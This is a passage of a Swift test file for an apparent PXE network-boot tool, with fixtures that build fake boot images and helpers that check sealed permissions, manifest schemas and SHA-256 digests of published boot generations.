    let descriptor = try openFile.takeDescriptorOwnership()
    let handle = FileHandle(fileDescriptor: descriptor, closeOnDealloc: true)
    let data = try handle.readToEnd() ?? Data()
    return String(decoding: data, as: UTF8.self)
}

private enum PublicationCorruption: CaseIterable, Sendable {
    case script
    case permissions
    case accessControlList
    case asset
}

private func addExtendedReadACL(to url: URL) throws {
    let process = Process()
    process.executableURL = URL(fileURLWithPath: "/bin/chmod")
    process.arguments = ["+a", "everyone allow read", url.path]
    try process.run()
    process.waitUntilExit()
    guard process.terminationStatus == 0 else {
        throw POSIXError(.EACCES)
    }
}

private func makeGenerationLegacyWorldReadable(_ root: URL) throws {
    let enumerator = FileManager.default.enumerator(at: root, includingPropertiesForKeys: nil, options: [])
    var directories = [root]
    while let url = enumerator?.nextObject() as? URL {
        var metadata = stat()
        guard lstat(url.path, &metadata) == 0 else {
            throw POSIXError(.init(rawValue: errno) ?? .EIO)
        }
        switch metadata.st_mode & S_IFMT {
        case S_IFDIR:
            directories.append(url)
        case S_IFREG:
            guard chmod(url.path, 0o444) == 0 else {
                throw POSIXError(.init(rawValue: errno) ?? .EIO)
            }
        default:
            throw POSIXError(.EINVAL)
        }
    }
    for directory in directories.sorted(by: { $0.pathComponents.count > $1.pathComponents.count }) {
        guard chmod(directory.path, 0o555) == 0 else {
            throw POSIXError(.init(rawValue: errno) ?? .EIO)
        }
    }
}

private final class PublicationFixture: @unchecked Sendable {
    static let recipeID = "org.pxease.tests.publication-fixture"
    static let recipeManifest = PXECore.BootRecipeManifest(recipes: [
        PXECore.BootRecipe(
            id: recipeID,
            displayName: "Publication mechanics fixture",
            family: .debian,
            architectures: [.x86_64],
            supportedFirmware: [.legacyBIOS, .uefiX64],
            secureBootPolicy: .unsupported,
            validatedReleasePatterns: ["13.0"],
            strategy: .linuxKernel,
            detection: .init(
                volumeLabelPatterns: ["*debian*"],
                requiredPathPatterns: ["casper/vmlinuz", "casper/initrd"]
            ),
            assets: [
                .init(role: "kernel", kind: .kernel, candidatePaths: ["casper/vmlinuz"]),
                .init(role: "initrd", kind: .initrd, candidatePaths: ["casper/initrd"]),
            ],
            kernelArguments: ["ip=dhcp", "boot=casper"],
            readinessTier: .ready,
            installationSourceStrategy: .generationHTTPISO,
            sourceArgumentName: "url",
            fixtureIDs: ["publication-mechanics-only"],
            notes: "Test-only recipe for publication mechanics; it is not product qualification evidence."
        ),
    ])

    let root: URL

    init() throws {
        root = FileManager.default.temporaryDirectory
            .appendingPathComponent("PXEPublicationTests-\(UUID().uuidString)", isDirectory: true)
        try FileManager.default.createDirectory(at: root, withIntermediateDirectories: true)
    }

    func publisher() -> BootScriptPublisher {
        BootScriptPublisher(
            libraryRoot: root,
            faultInjector: { _, _ in },
            recipeManifest: Self.recipeManifest,
            publicationBlockReasonForFamily: { _ in nil }
        )
    }

    func makeReadyImage(name: String) throws -> ManagedBootImage {
        let imageID = UUID()
        let isoData = Data("iso-\(name)".utf8)
        let kernelData = Data("kernel-\(name)".utf8)
        let initrdData = Data("initrd-\(name)".utf8)
        let iso = root.appendingPathComponent("Images/\(imageID.uuidString).iso")
        let kernel = assetURL(for: imageID, name: "casper/vmlinuz")
        let initrd = assetURL(for: imageID, name: "casper/initrd")
        try FileManager.default.createDirectory(at: iso.deletingLastPathComponent(), withIntermediateDirectories: true)
        try FileManager.default.createDirectory(at: kernel.deletingLastPathComponent(), withIntermediateDirectories: true)
        try isoData.write(to: iso)
        try kernelData.write(to: kernel)
        try initrdData.write(to: initrd)
        try FileManager.default.setAttributes([.posixPermissions: 0o644], ofItemAtPath: iso.path)
        try FileManager.default.setAttributes([.posixPermissions: 0o644], ofItemAtPath: kernel.path)
        try FileManager.default.setAttributes([.posixPermissions: 0o644], ofItemAtPath: initrd.path)
        return ManagedBootImage(
            id: imageID,
            originalFilename: "publication-fixture-\(name).iso",
            storedFilename: "\(imageID.uuidString).iso",
            byteCount: Int64(isoData.count),
            sha256: publicationDigest(isoData),
            importedAt: Date(),
            classification: ISOClassification(
                family: .debian,
                displayName: name,
                version: "13.0",
                architecture: .x86_64,
                supportedFirmware: [.bios, .uefiX64],
                requiredRelativePaths: ["casper/vmlinuz", "casper/initrd"],
                recipeID: Self.recipeID,
                kernelArguments: ["ip=dhcp", "boot=casper"]
            ),
            state: .ready,
            sourceIntegrityState: .verified,
            sourceIntegrity: SourceIntegrityRecord(
                byteCount: Int64(isoData.count),
                sha256: publicationDigest(isoData)
            ),
            extractedAssetIntegrityState: .verified,
            extractedAssetIntegrity: [
                ExtractedAssetIntegrityRecord(
                    relativePath: "casper/vmlinuz",
                    byteCount: Int64(kernelData.count),
                    sha256: publicationDigest(kernelData)
                ),
                ExtractedAssetIntegrityRecord(
                    relativePath: "casper/initrd",
                    byteCount: Int64(initrdData.count),
                    sha256: publicationDigest(initrdData)
                ),
            ]
        )
    }

    func assetURL(for imageID: UUID, name: String) -> URL {
        root.appendingPathComponent("Assets/\(imageID.uuidString)/\(name)")
    }

    func assetRoot(for imageID: UUID) -> URL {
        root.appendingPathComponent("Assets/\(imageID.uuidString)", isDirectory: true)
    }

    func isoURL(for imageID: UUID) -> URL {
        root.appendingPathComponent("Images/\(imageID.uuidString).iso")
    }
}

private func assertSealedGeneration(_ publication: BootPublication) throws {
    #expect(try publicationMode(publication.generationURL) == 0o550)
    #expect(try publicationMode(publication.generationURL.appendingPathComponent("Images")) == 0o550)
    let manifestURL = publication.generationURL.appendingPathComponent("manifest.json")
    #expect(try publicationMode(manifestURL) == 0o440)
    let manifest = try JSONDecoder().decode(BootGenerationManifest.self, from: Data(contentsOf: manifestURL))
    #expect(manifest.generationID == publication.generationID)
    #expect(manifest.catalogRevision == publication.catalogRevision)
    for script in manifest.scripts {
        let scriptURL = publication.generationURL.appendingPathComponent(script.relativePath)
        #expect(try publicationMode(scriptURL) == 0o440)
        #expect(try publicationDigest(scriptURL) == script.sha256)
        #expect((try Data(contentsOf: scriptURL)).count == script.byteCount)
    }
    for asset in manifest.assets {
        #expect(asset.route.hasPrefix("/assets/") || asset.route.hasPrefix("/unattended/"))
        #expect(asset.sha256.count == 64)
        #expect(asset.byteCount > 0)
        let assetURL = publication.generationURL.appendingPathComponent(asset.relativePath)
        #expect(try publicationMode(assetURL) == 0o440)
        #expect(try publicationDigest(assetURL) == asset.sha256)
        #expect(Int64((try Data(contentsOf: assetURL)).count) == asset.byteCount)
    }
    #expect(publication.payloadsAreSelfContained)
}

private func activeGenerationID(in root: URL) throws -> UUID? {
    try generationID(forPointer: "Active", in: root)
}

private func previousGenerationID(in root: URL) throws -> UUID? {
    try generationID(forPointer: "Previous", in: root)
}

private func generationID(forPointer name: String, in root: URL) throws -> UUID? {
    let pointer = root.appendingPathComponent("Boot/\(name)")
    guard FileManager.default.fileExists(atPath: pointer.path) else { return nil }
    let destination = try FileManager.default.destinationOfSymbolicLink(atPath: pointer.path)
    return UUID(uuidString: URL(fileURLWithPath: destination).lastPathComponent)
}

private func generationIDs(in root: URL) throws -> Set<UUID> {
    let generations = root.appendingPathComponent("Boot/Generations", isDirectory: true)
    guard FileManager.default.fileExists(atPath: generations.path) else { return [] }
    return Set(try FileManager.default.contentsOfDirectory(atPath: generations.path).compactMap(UUID.init(uuidString:)))
}

private func publicationMode(_ url: URL) throws -> mode_t {
    var metadata = stat()
    guard lstat(url.path, &metadata) == 0 else {
        throw POSIXError(.init(rawValue: errno) ?? .EIO)
    }
    return metadata.st_mode & mode_t(0o7777)
}

private struct PublicationIdentity: Equatable {
    let device: dev_t
    let inode: ino_t
}

private func publicationIdentity(_ url: URL) throws -> PublicationIdentity {
    var metadata = stat()
    guard lstat(url.path, &metadata) == 0 else {
        throw POSIXError(.init(rawValue: errno) ?? .EIO)
    }
    return PublicationIdentity(device: metadata.st_dev, inode: metadata.st_ino)
}

private func publicationOwner(_ url: URL) throws -> UInt32 {
    var metadata = stat()
    guard lstat(url.path, &metadata) == 0 else {
        throw POSIXError(.init(rawValue: errno) ?? .EIO)
    }
    return UInt32(metadata.st_uid)
}

private func rewriteAsLegacyGeneration(_ generationURL: URL) throws {
    let manifestURL = generationURL.appendingPathComponent("manifest.json")
    let digestURL = generationURL.appendingPathComponent("manifest.sha256")
    guard chmod(generationURL.path, 0o755) == 0,
          chmod(manifestURL.path, 0o600) == 0 else {
        throw POSIXError(.init(rawValue: errno) ?? .EIO)
    }
    var object = try #require(
        JSONSerialization.jsonObject(with: Data(contentsOf: manifestURL)) as? [String: Any]
    )
    object["schemaVersion"] = 1
    object.removeValue(forKey: "operationID")
    object.removeValue(forKey: "catalogSHA256")
    try JSONSerialization.data(withJSONObject: object, options: [.sortedKeys]).write(to: manifestURL)
    try FileManager.default.removeItem(at: digestURL)
    guard chmod(manifestURL.path, 0o440) == 0,
          chmod(generationURL.path, 0o550) == 0 else {
        throw POSIXError(.init(rawValue: errno) ?? .EIO)
    }
}

private func rewriteAsSchemaV2Generation(_ generationURL: URL) throws {
    let manifestURL = generationURL.appendingPathComponent("manifest.json")
    let digestURL = generationURL.appendingPathComponent("manifest.sha256")
    guard chmod(manifestURL.path, 0o600) == 0,
          chmod(digestURL.path, 0o600) == 0 else {
        throw POSIXError(.init(rawValue: errno) ?? .EIO)
    }
    var object = try #require(
        JSONSerialization.jsonObject(with: Data(contentsOf: manifestURL)) as? [String: Any]
    )
    object["schemaVersion"] = 2
    object.removeValue(forKey: "menuEntries")
    object.removeValue(forKey: "menuDefaultEntryID")
    object.removeValue(forKey: "menuTimeoutMilliseconds")
    object.removeValue(forKey: "publicationKind")
    object.removeValue(forKey: "qualificationRequiredProfileIDs")
    object.removeValue(forKey: "qualificationAdmissions")
    let data = try JSONSerialization.data(withJSONObject: object, options: [.sortedKeys])
    try data.write(to: manifestURL)
    let digest = publicationDigest(data) + "\n"
    try Data(digest.utf8).write(to: digestURL)
    guard chmod(manifestURL.path, 0o440) == 0,
          chmod(digestURL.path, 0o440) == 0 else {
        throw POSIXError(.init(rawValue: errno) ?? .EIO)
    }
}

private func publicationDigest(_ data: Data) -> String {
    SHA256.hash(data: data).map { String(format: "%02x", $0) }.joined()
}

private func publicationDigest(_ url: URL) throws -> String {
    publicationDigest(try Data(contentsOf: url))
}
